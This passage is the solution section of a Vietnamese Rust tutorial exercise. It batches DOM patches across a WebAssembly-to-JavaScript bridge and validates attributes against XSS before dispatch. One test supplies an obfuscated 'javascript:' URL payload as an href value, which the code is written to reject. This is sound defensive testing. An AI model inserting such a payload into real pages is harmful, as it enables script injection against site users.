Để bảo đảm **tính nguyên tử khi gặp lỗi XSS** (không xả dở dang lệnh sang JS nếu một bản vá ở cuối danh sách vi phạm `UnsafeUrlScheme`), hãy chạy vòng kiểm tra toàn bộ `patches` trước (xác thực `path` tồn tại trong `handles` + chạy `validate_attr_name` và `validate_url_attr` cho `AttrChanged`), sau đó ở lượt thứ hai mới đẩy tất cả vào `queue_text_update` / `queue_attr_update` rồi gọi `bridge.flush_batch()`.
</details>

<details><summary><b>Bài tập 3 — Lời giải</b></summary>

```rust
pub fn dispatch_patches_via_wasm_batch(
    bridge: &mut WasmDomBridge,
    handles: &[JsHandle],
    patches: &[Patch],
) -> Result<usize, FrontendError> {
    // Pha 1: Kiểm chứng toàn bộ đường dẫn & an toàn XSS trước khi ghi vào bộ nhớ tuyến tính.
    for patch in patches {
        let idx = patch_target_index(patch);
        if idx >= handles.len() {
            return Err(FrontendError::InvalidPatchPath {
                path: vec![idx],
                reason: "chỉ số nút vượt ngoài bảng tay cầm JsHandle".into(),
            });
        }
        if let Patch::AttrChanged { name, value, .. } = patch {
            validate_attr_name(name)?;
            validate_url_attr(name, value)?;
        }
    }

    // Pha 2: Đẩy tất cả vào hàng đợi lô rồi xả sang JS trong 1 lần vượt ranh giới.
    for patch in patches {
        let handle = handles[patch_target_index(patch)];
        match patch {
            Patch::TextChanged { text, .. } => bridge.queue_text_update(handle, text),
            Patch::AttrChanged { name, value, .. } => {
                bridge.queue_attr_update(handle, name, value)
            }
            _ => {}
        }
    }
    Ok(bridge.flush_batch())
}

fn patch_target_index(patch: &Patch) -> usize {
    match patch {
        Patch::Replaced { path, .. }
        | Patch::TextChanged { path, .. }
        | Patch::AttrChanged { path, .. }
        | Patch::AttrRemoved { path, .. }
        | Patch::ChildInserted { path, .. }
        | Patch::ChildRemoved { path, .. }
        | Patch::ChildMoved { path, .. } => path.first().copied().unwrap_or(0),
    }
}

#[test]
fn exercise_3_wasm_batch_dispatches_safely_and_rejects_xss_before_crossing() {
    let mut bridge = WasmDomBridge::new();
    let handles = vec![bridge.alloc_node("Cũ 0"), bridge.alloc_node("Cũ 1")];

    let evil_patches = vec![
        Patch::TextChanged { path: vec![0], text: "Hợp lệ".into() },
        Patch::AttrChanged {
            path: vec![1],
            name: "href".into(),
            value: "java\tscript:alert(1)".into(),
        },
    ];
    let err = dispatch_patches_via_wasm_batch(&mut bridge, &handles, &evil_patches);
    assert!(matches!(err, Err(FrontendError::UnsafeUrlScheme { .. })));
    assert_eq!(bridge.metrics().boundary_crossings, 0, "cấm vượt ranh giới khi có XSS");
    assert_eq!(bridge.read_node_text(handles[0]), Some("Cũ 0"));

    let safe_patches = vec![
        Patch::TextChanged { path: vec![0], text: "Mới 0".into() },
        Patch::TextChanged { path: vec![1], text: "Mới 1".into() },
        Patch::AttrChanged { path: vec![0], name: "class".into(), value: "active".into() },
        Patch::AttrChanged {
            path: vec![1],
            name: "href".into(),
            value: "https://leptos.dev/".into(),
        },
    ];
    let sent = dispatch_patches_via_wasm_batch(&mut bridge, &handles, &safe_patches).unwrap();
    assert_eq!(sent, 4);
    assert_eq!(bridge.metrics().boundary_crossings, 1);
    assert_eq!(bridge.read_node_text(handles[0]), Some("Mới 0"));
    assert_eq!(bridge.read_node_attr(handles[1], "href"), Some("https://leptos.dev/"));
}

fn main() -> Result<(), FrontendError> {
    let mut bridge = WasmDomBridge::new();
    let h = [bridge.alloc_node("0"), bridge.alloc_node("1")];
    let patches = vec![
        Patch::TextChanged { path: vec![0], text: "Sẵn sàng".into() },
        Patch::AttrChanged { path: vec![1], name: "href".into(), value: "https://rust-lang.org".into() },
    ];
    let count = dispatch_patches_via_wasm_batch(&mut bridge, &h, &patches)?;
    assert_eq!(count, 2);
    assert_eq!(bridge.metrics().boundary_crossings, 1);
    println!("Bài tập 3 hoàn tất: đồng bộ {} bản vá qua 1 lần vượt cầu WASM↔JS!", count);
    Ok(())
}
```
</details>

---

## Tài liệu gốc & Đọc thêm

1. Tokio Contributors — *`axum` Web Framework & Extractor Architecture* (<https://docs.rs/axum/>).
2. The Rust and WebAssembly Working Group — *The Rust and WebAssembly Book* (<https://rustwasm.github.io/docs/book/>) & *Leptos Reactive Book*.
3. Evan Czaplicki — *The Elm Architecture (TEA)*, *Tauri 2.0 Architecture* & *Learn `wgpu`*.
